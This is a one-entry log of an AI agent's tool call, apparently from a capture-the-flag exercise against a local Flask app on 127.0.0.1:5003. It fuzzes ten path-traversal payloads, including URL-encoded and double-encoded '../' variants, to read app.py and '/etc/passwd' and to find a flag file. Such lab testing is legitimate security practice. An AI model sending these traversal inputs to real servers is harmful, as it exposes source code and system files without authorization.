# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试 Flask 静态目录穿越与静态目录下是否存在 flag 文件","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"max-body-size":400,"max-requests":10,"timeout":10,"url":"http://127.0.0.1:5003{{params(path)}}","variables":{"path":["/static/flag.txt","/static/flag","/static/../app.py","/static/..%2fapp.py","/static/%2e%2e/app.py","/static/js/../../app.py","/static/../../etc/passwd","/static/..%252fapp.py","/static/js/scripts.js/../../app.py","/static/js/../scripts.js"]}},"identifier":"static_traversal_probe"}
```

